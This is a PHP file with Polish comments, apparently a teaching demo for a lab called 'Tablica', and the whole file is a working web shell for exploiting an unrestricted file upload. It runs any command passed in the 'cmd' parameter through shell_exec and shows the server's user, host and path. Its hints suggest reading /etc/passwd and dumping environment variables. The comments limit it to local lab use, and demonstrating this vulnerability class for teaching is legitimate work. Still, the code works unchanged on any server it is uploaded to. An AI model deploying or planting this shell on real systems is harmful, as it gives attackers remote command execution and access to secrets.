<?php
// ==========================================================================
//  shell.php — DEMONSTRACYJNY web-shell do laboratorium "Tablica"
//
//  Pokazuje skutek podatności "unrestricted file upload -> RCE" (php2shell):
//  skoro serwer wykonuje wgrany plik .php, to przez wgrany plik można
//  uruchamiać polecenia systemowe w kontenerze serwera.
//
//  WYŁĄCZNIE do lokalnego pokazu/nauki. Nie wystawiać do internetu.
// ==========================================================================

$cmd = $_REQUEST['cmd'] ?? '';

function run($c) {
    return $c === '' ? '' : (string) @shell_exec($c . ' 2>&1');
}

// Kontekst serwera — żeby na pokazie od razu było widać "gdzie jesteśmy".
$ctx = [
    'id'      => trim(run('id')),
    'host'    => trim(run('hostname')),
    'cwd'     => trim(run('pwd')),
    'php'     => phpversion(),
    'server'  => $_SERVER['SERVER_SOFTWARE'] ?? '?',
];
$out = run($cmd);
?>
<!doctype html>
<html lang="pl">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>php2shell — demo</title>
<style>
  :root{ --bg:#0b0f10; --panel:#11181a; --line:#1f2b2d; --txt:#d7e4d7;
         --dim:#6f8a78; --accent:#39d353; --warn:#ffb454; --mono:ui-monospace,SFMono-Regular,Menlo,Consolas,monospace; }
  *{box-sizing:border-box}
  body{margin:0;background:var(--bg);color:var(--txt);font-family:var(--mono);
       font-size:14px;line-height:1.5;padding:18px}
  .wrap{max-width:860px;margin:0 auto}
  h1{font-size:1.15rem;margin:0 0 2px;color:var(--accent);letter-spacing:.02em}
  h1 .p{color:var(--txt)}
  .warn{color:var(--warn);font-size:.8rem;margin:0 0 14px}
  .ctx{background:var(--panel);border:1px solid var(--line);border-radius:8px;
       padding:10px 12px;margin-bottom:14px;font-size:.82rem}
  .ctx div{white-space:pre-wrap;word-break:break-word}
  .ctx .k{color:var(--dim);display:inline-block;min-width:66px}
  form{display:flex;gap:8px;margin-bottom:12px}
  .prompt{color:var(--accent);align-self:center}
  input[name=cmd]{flex:1;background:#060a0b;border:1px solid var(--line);color:var(--txt);
       font-family:var(--mono);font-size:14px;padding:10px 12px;border-radius:7px;outline:none}
  input[name=cmd]:focus{border-color:var(--accent)}
  button{background:var(--accent);color:#06240f;border:0;border-radius:7px;font-weight:700;
       font-family:var(--mono);padding:0 16px;cursor:pointer}
  pre{background:#060a0b;border:1px solid var(--line);border-radius:8px;padding:14px;
       margin:0;white-space:pre-wrap;word-break:break-word;min-height:60px}
  .hint{color:var(--dim);font-size:.78rem;margin-top:12px}
  .hint code{color:var(--txt)}
  a{color:var(--accent)}
</style>
</head>
<body>
<div class="wrap">
  <h1>php2shell<span class="p"> — wykonywanie poleceń na serwerze</span></h1>
  <p class="warn">● Demo laboratoryjne. Ten plik został WGRANY przez formularz i jest wykonywany przez serwer.</p>

  <div class="ctx">
    <div><span class="k">user</span><?= htmlspecialchars($ctx['id']) ?></div>
    <div><span class="k">host</span><?= htmlspecialchars($ctx['host']) ?></div>
    <div><span class="k">pwd</span><?= htmlspecialchars($ctx['cwd']) ?></div>
    <div><span class="k">php</span><?= htmlspecialchars($ctx['php']) ?> &nbsp;·&nbsp; <?= htmlspecialchars($ctx['server']) ?></div>
  </div>

  <form method="get">
    <span class="prompt">$</span>
    <input name="cmd" value="<?= htmlspecialchars($cmd) ?>" autofocus autocomplete="off"
           placeholder="np. id ; ls -la ; uname -a ; cat /etc/passwd">
    <button type="submit">uruchom</button>
  </form>

  <pre><?= htmlspecialchars($out) !== '' ? htmlspecialchars($out) : 'wpisz polecenie i naciśnij „uruchom"…' ?></pre>

  <p class="hint">Przykłady do pokazu: <code>id</code>, <code>uname -a</code>, <code>ls -la /var/www/html</code>,
     <code>cat /etc/passwd</code>, <code>env</code>. Można też przez URL:
     <code>?cmd=whoami</code>.</p>
</div>
</body>
</html>
